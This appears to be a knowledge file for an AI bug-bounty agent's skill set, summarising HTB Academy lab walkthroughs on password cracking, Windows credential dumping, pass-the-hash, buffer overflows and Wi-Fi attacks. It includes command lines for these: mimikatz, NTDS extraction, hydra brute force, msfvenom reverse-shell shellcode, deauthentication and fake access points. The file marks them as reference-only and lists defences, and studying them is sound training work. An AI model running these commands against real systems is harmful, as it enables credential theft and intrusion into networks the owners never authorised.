# HTB Academy — password attacks, hashcat, buffer overflows, Wi-Fi

> Paraphrased source notes distilled 2026-12-15 from https://3bdo-fathi.github.io (mirror: `knowledge/3bdo-fathi/`). Part of skill `bb-hunt-methodology`; the Floor (`SYSTEM-PROMPT.md §1`) outranks every line here, and `SKILL.md §4` lists the standing overrides. Each `## Bucket summary` ends with the **floor flags** for this file — those items are reference-only. Techniques are leads for hypotheses, never evidence; prove on-target and pass the 8-gate.

## HTB Labs Part 19 - Password Attacks
source: https://3bdo-fathi.github.io/posts/htb-academy-part-19-password-attacks/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-19-password-attacks.md
relevance: infra-internal (lab walkthrough; credential/cracking tradecraft, reference-only for web)
### Topics (complete)
- Module setup: login to Linux (ssh) / Windows (xfreerdp /dynamic-resolution); resources = username.list, password.list, custom.rule
- Network Services: brute-force WinRM (crackmapexec), SSH/RDP (hydra), SMB (msf smb_login), then shares via crackmapexec/smbclient
- Password Mutations: hashcat rule-based wordlist mutation; length-filter big lists; pivot brute-force to a faster service (FTP) assuming reuse
- Password Reuse / Default Passwords: default-cred search tool (`creds search <product>`), test candidates against MySQL
- Attacking SAM: registry hives SAM/SECURITY/SYSTEM saved with reg save, moved by impacket smbserver, parsed with secretsdump / crackmapexec --sam / --lsa; NT hash cracked -m 1000
- Attacking LSASS: Task Manager "Create dump file", transfer, pypykatz lsa minidump, crack NTLM
- Attacking AD & NTDS.dit: username-anarchy to generate usernames from real names; vssadmin shadow copy to copy NTDS.dit + SYSTEM; secretsdump -ntds LOCAL or crackmapexec --ntds
- Credential Hunting in Windows: files on desktop/share folders, LaZagne all, hardcoded creds in admin scripts and editor tabs
- Credential Hunting in Linux: mutation of a hinted password; firefox_decrypt.py to recover saved browser logins
- Passwd/Shadow/Opasswd: readable shadow backups; $6$ = SHA-512 crypt, hashcat -m 1800
- Pass the Hash: evil-winrm -H, xfreerdp /pth (needs DisableRestrictedAdmin=0), mimikatz sekurlsa::pth, Invoke-TheHash Invoke-WMIExec, impacket psexec/wmiexec -hashes
- Pass the Ticket (Windows): mimikatz sekurlsa::tickets /export, kerberos::ptt; Rubeus dump /nowrap, ptt /ticket:; Enter-PSSession
- Pass the Ticket (Linux): realm list, keytab discovery (find / -name *keytab*), KeyTabExtract, ccache in /tmp, KRB5CCNAME, smbclient -k, Linikatz, nc file transfer, chisel+proxychains pivot (stub)
- Protected Files / Archives: ssh2john, zip2john, office2john, keepass2john (python3 port), john --wordlist
- Capstone & Lab Medium/Hard: FTP brute-force -> id_rsa -> .bash_history leaks root pw; SMB share Docs.zip -> docx password -> creds -> MySQL creds table -> id_rsa passphrase crack; KeePass .kdbx crack -> SMB share Backup.vhd -> qemu-nbd + cryptsetup bitlkOpen brute-force -> SAM/SYSTEM -> Admin hash
- Defense/MITRE: T1110.002, T1003, T1555; Credential Guard, LSASS access events 4656/4663, slow hashes (Argon2id/bcrypt/PBKDF2)
### Techniques, checks & commands
- Service brute force (lab only): `crackmapexec winrm <ip> -u username.list -p password.list | grep '+'`; `hydra -L u.list -P p.list ssh://<ip>`; `hydra ... rdp://<ip>`; `hydra -l sam -P list ftp://<ip> -t 48`; msf `auxiliary/scanner/smb/smb_login` (set user_file/pass_file/rhosts); hydra cannot do SMB cleanly. Decision rule: if a user's password is hard to crack on a slow service (SSH), brute-force a faster service with same account (FTP) and test reuse.
- Mutation: `hashcat --force password.list -r custom.rule --stdout | sort -u > mut_password.list` (~94k lines from a base list); trim by length `awk 'length($0) >= 10' mut.list`. Single hinted password also mutates: base word -> leetspeak/append-symbol variants.
- Default creds: `creds search <product>` (default-credentials CLI), try each against the service client (`mysql -u U -pP` no space).
- Username generation: `username-anarchy -i names.txt > usernames.txt` (first.last, flast, etc.).
- SAM/LSA: `reg save HKLM\SAM|SECURITY|SYSTEM`; `smbserver.py -smb2support CompData ./`; `secretsdump.py -sam SAM -security SECURITY -system SYSTEM LOCAL`; `crackmapexec smb <ip> --local-auth -u U -p P --sam|--lsa|--ntds`.
- LSASS: dump via Task Manager or equivalents; `pypykatz lsa minidump lsass.dmp | grep <user> -B 4`; `hashcat -m 1000 hash.txt rockyou.txt`.
- NTDS: `vssadmin CREATE SHADOW /For=C:`; `copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopyN\Windows\NTDS\NTDS.dit` and `...\system32\config\SYSTEM`; `secretsdump.py -ntds NTDS.dit -system SYSTEM LOCAL`. Requires Administrators/Domain Admins.
- Cred hunting: LaZagne `lazagne.exe all`; `python3 firefox_decrypt.py` (needs py3.9+, choose profile); grep `.bash_history | grep root`; look at `.backups/shadow.bak`, scripts with hardcoded default passwords, editor tab files.
- Hash modes: NTLM 1000, sha512crypt 1800; hash quoting in shell with single quotes ($ chars).
- PtH: `evil-winrm -i IP -u U -H HASH`; `xfreerdp /v:IP /u:U /pth:HASH` after `reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f`; `mimikatz privilege::debug sekurlsa::logonpasswords`; `sekurlsa::pth /user:U /rc4:H /domain:D /run:cmd.exe`; `Invoke-WMIExec -Target -Domain -Username -Hash -Command`; impacket `psexec.py U@IP -hashes :NT`. Note: impacket failed for non-admin Remote Management Users member, evil-winrm worked (WinRM only needs RM group).
- PtT: `sekurlsa::tickets /export` (ticket names ending `$@krbtgt` = machine; `user@krbtgt` = user TGT); `kerberos::ptt <kirbi>`; `Rubeus.exe dump /nowrap`; `Rubeus.exe ptt /ticket:<b64>`; `Enter-PSSession -ComputerName DC01`.
- Linux Kerberos: `realm list` (permitted groups); `crontab -l` to find scripts using keytabs; `python3 keytabextract.py file.keytab` yields NTLM/AES/AES256 hashes; `export KRB5CCNAME=/tmp/krb5cc_...`; `klist`; `smbclient //dc01/share -k -c ls -no-pass`; `linikatz.sh | grep host -i -B1` finds SSSD ccache path (/var/lib/sss/db/ccache_DOMAIN); Linux AD-joined login form `user@domain@host`.
- Protected files: `ssh2john.py id_rsa > h; john --wordlist=rockyou.txt h`; `zip2john`, `office2john.py`, `keepass2john` (py2 original; patched py3 needed); `john --wordlist=mut_password.list h`. BitLocker VHD: `qemu-nbd -c /dev/nbd0 --format=vpc Backup.vhd`; `cryptsetup bitlkOpen /dev/nbd0p2 name` brute-forced via script; mount, then read SAM/SYSTEM from it.
- Transfers: python3 http.server, PowerShell WebClient.UploadFile to a crude upload server, `iwr -uri ... -outfile`, nc listener/sender, impacket smbserver.
- Pitfalls: chmod 600 id_rsa before ssh -i; cracking password manager/archives with context-mutated wordlist; reuse across services.
### Maps to
- reference-only for web; hash-mode knowledge loosely maps to `methodology/cards/vuln/hacking-jwt-json-web-tokens.md` (offline cracking of HMAC secrets), `methodology/cards/vuln/reset-password.md` (not directly). Skills: `jwt`, `api-misconfig`, `cloud-and-ad`.


## HTB Labs Part 32 - Cracking Passwords with Hashcat
source: https://3bdo-fathi.github.io/posts/htb-academy-part-32-cracking-passwords-with-hashcat/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-32-cracking-passwords-with-hashcat.md
relevance: reference-only (offline cracking tooling; touches web via leaked app hashes / JWT secrets)
### Topics (complete)
- Hashcat overview and basic MD5 generation
- Identifying hashes: hashid, XOR cipher via pwntools (`from pwn import xor`), Drupal `$S$` = Drupal 7+
- Hashcat overview: finding modes via `--example-hashes`
- Dictionary attack (-a 0), Combination (-a 1), Mask (-a 3, custom charset -1), Hybrid (-a 6 wordlist+mask, -a 7 mask+wordlist)
- Rules: custom rule file (`c so0 si1 se3 ss5 sa@ $2 $0 $2 $0`)
- Cracking common hashes: NTLM (1000), SHA1 (100), MD5 (0), 7z (11600 via 7z2hashcat.pl), NetNTLMv2 (5600), Kerberoast TGS (13100), MS Cache 2 (2100), Cisco-ASA MD5 (2410)
- Wireless handshakes: hcxpcapngtool -o out.22000 cap; hashcat -m 22000 (covers MIC and PMKID)
- Capstone: SQLi-obtained SHA-1 hash cracked; frequency analysis of NTDS NTLM hashes to find most common password then crack only that hash
### Techniques, checks & commands
- Identify: `hashid '<hash>'`; `hashcat --example-hashes | grep '<name>' -B 1` to get mode; hash prefix hints ($6$ sha512crypt, $S$ Drupal7, 32 hex md5/NTLM ambiguity -> check source context).
- Attack modes: `hashcat -m 0 hash.txt rockyou.txt`; `-a 1 -m 0 hash.txt w1.txt w2.txt`; `-a 3 -m 0 hash.txt 'HASHCAT?l?l?l?l?l20?1?d' -1 02`; `-a 6 -m 100 hash.txt rockyou.txt '?d?s'`; `-a 0 -m 100 hash.txt rockyou.txt -r rule.txt`.
- Rule syntax used: c (capitalize), so0/si1/se3/ss5/sa@ (leet substitutions), $X append char.
- Archive hash extraction: `7z2hashcat.pl file.7z` -> mode 11600.
- Wi-Fi: `hcxpcapngtool -o x.22000 capture.cap`; `hashcat -m 22000 x.22000 rockyou.txt`.
- Password-reuse triage: count identical NT hashes (Counter on field 4 of secretsdump lines) and crack the most frequent first.
- Web-adjacent: app DB hashes from SQLi (MD5/SHA1/Drupal) are cracked offline with these modes; JWT HS256 secret cracking uses `hashcat -m 16500 jwt.txt wordlist` (mode not in post; context only).
### Maps to
- `methodology/cards/vuln/hacking-jwt-json-web-tokens.md` (HMAC secret cracking context), `methodology/cards/vuln/reset-password.md` (n/a), skills `jwt`, `sqli`.


## HTB Labs Part 35 - Stack-Based Buffer Overflows on Linux x86
source: https://3bdo-fathi.github.io/posts/htb-academy-part-35-stack-based-buffer-overflows-on-linux-x86/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-35-stack-based-buffer-overflows-on-linux-x86.md
relevance: reference-only (binary exploitation, local lab; not web)
### Topics (complete)
- Intro: locating the call to the vulnerable function (bowfunc) in main's disassembly
- Take Control of EIP: reading registers after overflow (EBP/EIP overwritten with filler)
- Determine length for shellcode: budget = space between EIP offset and end of buffer, NOP sled + shellcode (e.g. 100 + 150 = 250 bytes)
- Identification of bad characters: send 0x00-0xff after filler, dump stack memory, find bytes truncated/altered (\x00 \x09 \x0a \x20)
- Generating shellcode: msfvenom with --bad-chars; stack size check with `info proc all`
- Capstone leave_msg: `file`, pattern_create / pattern_offset to find EIP offset 2060, bad chars again, msfvenom reverse shell, return address from GDB, run outside GDB; SUID-root binary => root shell
### Techniques, checks & commands
- Workflow: `file bin` -> `gdb -q ./bin` -> `break <vuln func>` -> `run $(python -c 'print "\x55"*(OFFSET-256) + "".join(chr(x) for x in range(0,256)) + "\x66"*4')` -> `x/NNNxb $esp+500` to inspect where sequence breaks.
- Offset: `/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 2100`, run with the pattern as arg, read EIP (e.g. 0x37714336), `pattern_offset.rb -q <eip>`. Non-patterned filler can't give the offset.
- Identify the input-handling function with `objdump -d`.
- Payload layout: filler (offset - shellcode len) + shellcode + return address (little-endian). NOP sled (\x90) only needed to widen the landing margin or when return address has bad bytes.
- Shellcode: `msfvenom -p linux/x86/shell_reverse_tcp lhost=.. lport=.. --format c --arch x86 --platform linux --bad-chars "\x00\x09\x0a\x20"` (95 bytes here); listener `nc -lnvp 4444`; return address = start of buffer in GDB (+ offset), note stack addresses shift between GDB and normal run (env vars), so pad with NOPs in real use.
- Defences: stack canaries, ASLR, NX, safe string functions; SIGSEGV monitoring.
### Maps to
- reference-only; skill `memory-corruption` (not a web card).


## HTB Labs Part 36 - Stack-Based Buffer Overflows on Windows x86
source: https://3bdo-fathi.github.io/posts/htb-academy-part-36-stack-based-buffer-overflows-on-windows-x86/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-36-stack-based-buffer-overflows-on-windows-x86.md
relevance: reference-only (binary exploitation, local/lab; not web)
### Topics (complete)
- Debugging Windows programs: x32dbg open/attach, process name (cdextract)
- Fuzzing parameters: file-input fuzzing with growing "A" files (.wav) until EIP=41414141 (5000 bytes)
- Controlling EIP: pattern_create/pattern_offset (ASCII-to-hex of EIP chars; exact offset 4112 in lab)
- Identifying bad characters: ERC --bytearray, send 0x00-0xff after EIP, ERC --compare <ESP> file.bin
- Finding a return instruction: search module for `PUSH ESP; RET` (54C3) or `jmp esp`, prefer modules without ASLR/SafeSEH/rebase
- Jumping to shellcode: msfvenom windows/shell_reverse_tcp, NOP sled (32 x \x90), pack('<L', addr) EIP; run as admin shortcut -> admin shell
- Remote fuzzing: socket loop sending increasing A-buffers to a TCP service (CloudMe on 8888), `breakpoint()` for stepwise, crash at ~1500 bytes
- Remote exploitation: swap msfvenom payload into public exploit template; CloudMe 8889
- Capstone win32bof.exe: fuzz step 50 -> crash ~500; pattern_create -l 500 -> EIP 70413670 -> offset 469; iterative bad chars (\x00 \x0A \x0D) regenerating bytearray each round; jmp esp 0x621014E3 in a non-protected module; exploit script offset+EIP+NOPs+shellcode; admin shell
### Techniques, checks & commands
- Fuzz: `python -c "print('A'*5000, file=open('fuzz.wav','w'))"`; network fuzz loop `range(0,10000,50)` with `s.send(b'A'*i)`.
- Offset: `pattern_create.rb -l N`, send, read EIP, `pattern_offset.rb -q 0x<EIP>` (remember little-endian ASCII).
- Bad char loop (ERC/mona style): `ERC --bytearray` (or `-bytes 0x00,0x0A` to exclude known bad), send, `ERC --compare <ESP> <ByteArray_N.bin>`, remove the first mismatching byte, regenerate, repeat until clean (a bad byte can mask following bytes).
- Return gadget: pick address with no null/bad bytes from a module without protections; `jmp esp` search in debugger.
- Payload: `msfvenom -p windows/shell_reverse_tcp LHOST=.. LPORT=4444 -f python -b '\x00\x0A\x0D'`; layout `b"A"*offset + pack('<L', ret) + b"\x90"*32 + buf`.
- Always develop against a local copy in a debugger, exploit remote only the proven chain.
- Mitigations: /GS, DEP, ASLR, SafeSEH; crash telemetry (Event ID 1000, 0xc0000005).
### Maps to
- reference-only; skill `memory-corruption`.


## HTB Labs Part 37 - Attacking Wi-Fi Protected Setup (WPS)
source: https://3bdo-fathi.github.io/posts/htb-academy-part-37-attacking-wifi-protected-setup-wps/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-37-attacking-wifi-protected-setup-wps.md
relevance: reference-only (wireless; lab VM, not web; offline/lab-only phrasing)
### Topics (complete)
- WPS reconnaissance: monitor mode (airmon-ng or `iw dev wlan0 interface add mon0 type monitor`), `airodump-ng --wps`
- Online PIN brute force with reaver (PIN split design flaw: two halves, ~10,000 + 1,000 guesses)
- Null/empty PIN test (`-p " "`), partial-PIN completion (`-p 8487`)
- Secured APs: lockout after N failed attempts (3 here), reaver waits (~60s) and resumes
- Multiple pre-defined PINs: vendor/BSSID-derived default-PIN generators (wpspin -A, Default-wps-pin.py), looped reaver with `--max-attempts=1 -l 100 -r 3:45`
- Vendor lookup via OUI (`grep -i "F8-CE-72" /var/lib/ieee-data/oui.txt`)
- Pixie Dust (offline, weak PRNG nonces): OneShot `-K`, reaver `-K 1 -vvv`
- Push Button Configuration: OneShot `--pbc`, connect with PSK
- Capstone: identify BSSIDs, default-PIN lists and Pixie Dust
### Techniques, checks & commands
- Recon: `iwconfig`; `sudo airmon-ng start wlan0`; `sudo airodump-ng --wps --ignore-negative-one wlan0mon`; `airodump-ng mon0 --wps -c <ch>`.
- Online: `reaver -i mon0 -b <BSSID> -c <ch> [-v]`; `-p <PIN or partial>`; null PIN `-p " "`.
- Offline: `python3 /opt/OneShot/oneshot.py -b <BSSID> -i wlan0mon -K`; PBC `oneshot.py -i wlan0mon --pbc`.
- PIN list: `wpspin -A <BSSID> | grep -Eo '\b[0-9]{8}\b'` then loop reaver per PIN grepping for "PSK".
- Cleanup: `iw wlan0mon del; airmon-ng stop wlan0mon`.
- Defence: disable WPS, WIPS detecting EAP-WSC floods, WPA3-Enterprise.
### Maps to
- reference-only (no web card). Out-of-scope for web bug bounty.


## HTB Labs Part 40 - Wi-Fi Penetration Testing Basics
source: https://3bdo-fathi.github.io/posts/htb-academy-part-40-wifi-penetration-testing-basics/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-40-wifi-penetration-testing-basics.md
relevance: reference-only (wireless lab; not web)
### Topics (complete)
- Wi-Fi interfaces: `iw list` (supported interface modes), `iwlist scan` cell listing
- Interface modes: managed, ad-hoc, master, mesh, monitor
- Aircrack-ng essentials: airmon-ng (check/kill problem processes, driver name), airodump-ng (channel, band `--band a` for 5GHz, clients vs BSSID), airgraph-ng (CAPR client-AP graph, CPG common-probe graph from airodump CSV), aireplay-ng (`--test` injection, `--deauth`), airdecap-ng (decrypt capture with PSK, then Wireshark filter `http.request.method == "POST"` for cleartext creds), aircrack-ng (WEP `-K` on .ivs; WPA with `-w wordlist`)
- Connecting to Wi-Fi: WPA-PSK, WEP key, WPA-Enterprise (PEAP, username/password, no CA cert option)
- Finding hidden SSIDs: wait for client probe/deauth reveals; `mdk3 wlan0mon p -b u -c 1 -t <BSSID>` (brute-force by charset) or `-f wordlist`
- Bypassing MAC filtering: observe allowed client MACs in airodump, then `ifconfig wlan0 down; macchanger wlan0 -m <MAC>; ifconfig wlan0 up`
- Capstone: reveal hidden SSID, capture WPA handshake via targeted deauth, crack with aircrack-ng, spoof MAC, connect
### Techniques, checks & commands
- Monitor: `airmon-ng start wlan0` -> wlan0mon; `iw dev wlan0mon set channel 11`.
- Capture handshake: `airodump-ng -c <ch> --bssid <BSSID> -w capture wlan0mon` + `aireplay-ng --deauth 10 -a <BSSID> -c <client> wlan0mon`; crack `aircrack-ng -w wordlist.txt -b <BSSID> capture-01.cap` (or hcxpcapngtool + hashcat 22000).
- Decrypt offline capture: `airdecap-ng -p '<psk>' -e "<ESSID>" file.cap` -> `file-dec.cap`.
- Cleartext web-login capture over unencrypted HTTP once decrypted illustrates why TLS matters (CWE-319).
- Defence: WIDS for deauth floods, 802.11w PMF, WPA3-Enterprise, detect duplicate BSSIDs/evil twins.
### Maps to
- reference-only; only tangential: HTTP POST credentials in cleartext (no web card needed).


## HTB Labs Part 41 - Wired Equivalent Privacy (WEP) Attacks
source: https://3bdo-fathi.github.io/posts/htb-academy-part-41-wired-equivalent-privacy-wep-attacks/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-41-wired-equivalent-privacy-wep-attacks.md
relevance: reference-only (wireless lab; legacy crypto; not web)
### Topics (complete)
- WEP encryption internals: RC4 seed = IV + key, CRC32 ICV (python demo of checksum on plaintext)
- Finding IVs in Wireshark (802.11 Data -> WEP parameters)
- ARP request replay attack (`aireplay-ng -3`) to generate IVs, then aircrack-ng on the capture
- Fragmentation attack (`-5`) -> PRGA .xor -> packetforge-ng forged ARP -> interactive replay (`-2`) + `-3`
- KoreK chopchop (`-4`) -> .xor + decrypted cap (tcpdump to read client/AP IPs) -> packetforge-ng -> replay
- Cafe Latte (`-6 -D` + airbase-ng fake AP with `-W 1 -L`, deauth the client so it associates and emits ARP) -> aircrack-ng
- Additional cracking: `aircrack-ng -K file.ivs` (PTW/KoreK), scripted advanced decryption of a WEP cap
- Capstone: chopchop + forged ARP + replay on "PixelForge", key without colons used to connect
### Techniques, checks & commands
- Capture: `airodump-ng wlan0mon -c <ch> -w WEP` (keep running); crack: `aircrack-ng -b <BSSID> WEP-01.cap` once #Data large enough.
- ARP replay: `aireplay-ng -3 -b <BSSID> -h <client MAC> wlan0mon` until ARP requests read > 0.
- Fragmentation: `aireplay-ng -5 -b <BSSID> -h <client> wlan0mon`; `packetforge-ng -0 -a <BSSID> -h <client> -k 255.255.255.255 -l 255.255.255.255 -y fragment-*.xor -w forgedarp.cap`; `aireplay-ng -2 -r forgedarp.cap -h <client> wlan0mon`.
- Chopchop: `aireplay-ng -4 ...`; `tcpdump -s 0 -n -e -r replay_dec-*.cap` for IPs; forge with real `-k AP_IP -l CLIENT_IP`.
- Cafe Latte: `aireplay-ng -6 -D -b <BSSID> -h <client> wlan0mon` + `airbase-ng -c 1 -a <BSSID> -e "<ESSID>" wlan0mon -W 1 -L` + `aireplay-ng -0 10 -a <BSSID> -c <client>`.
- Defence: ban WEP, 802.1X EAP-TLS/PEAP, monitor ARP injection floods.
### Maps to
- reference-only; none.

## Bucket summary (htb-infra-d)
- posts covered: 7/7 (all fully read; image-only content such as screenshots not visible)
- new-card candidates: none for web. Infra/reference candidates only (no existing cards): offline password/hash cracking cookbook (hashcat modes/attack types/rules, john *2john converters), Windows credential dumping + PtH/PtT, Linux Kerberos keytab/ccache abuse, stack BOF workflow (Linux/Windows x86), Wi-Fi attacks (WPS/WEP/WPA handshake, hidden SSID, MAC filter bypass). Only tangential web hook: hashcat -m 16500 for JWT HS256 already covered in cards/vuln/hacking-jwt-json-web-tokens.md.
- arsenal candidates: none
- floor flags: LSASS/SAM/NTDS credential dumping, PtH/PtT, lateral movement with reverse shells (Part 19) = infra post-exploitation, reference-only; credential reuse/brute force of FTP/SSH/SMB/RDP/WinRM services (reference-only, never against targets without explicit scope; found credentials must be reported, not reused); WPS PIN brute force, WEP/WPA cracking, deauth floods, evil-twin/Cafe Latte fake AP, MAC spoofing (Parts 37/40/41) = wireless attacks vs real people's networks, reference-only; stack buffer overflow shellcode/reverse-shell payloads (Parts 35/36) = reference-only.

---

## Completeness-pass additions (2026-12-15)

> Items a second, independent pass found missing from the first distillation (checked against the source posts' headings and command blocks).

###HTB Academy Part 32 - Cracking Passwords with Hashcat
source: knowledge/3bdo-fathi/htb-academy/htb-academy-part-32-cracking-passwords-with-hashcat.md
- [Hash-mode lookup] `hashcat --example-hashes | grep '<name>' -B 1` finds the -m number for a hash family (post uses Cisco-ASA MD5); `hashcat --force <wordlist> -r custom.rule --stdout | sort` previews rule output without cracking.
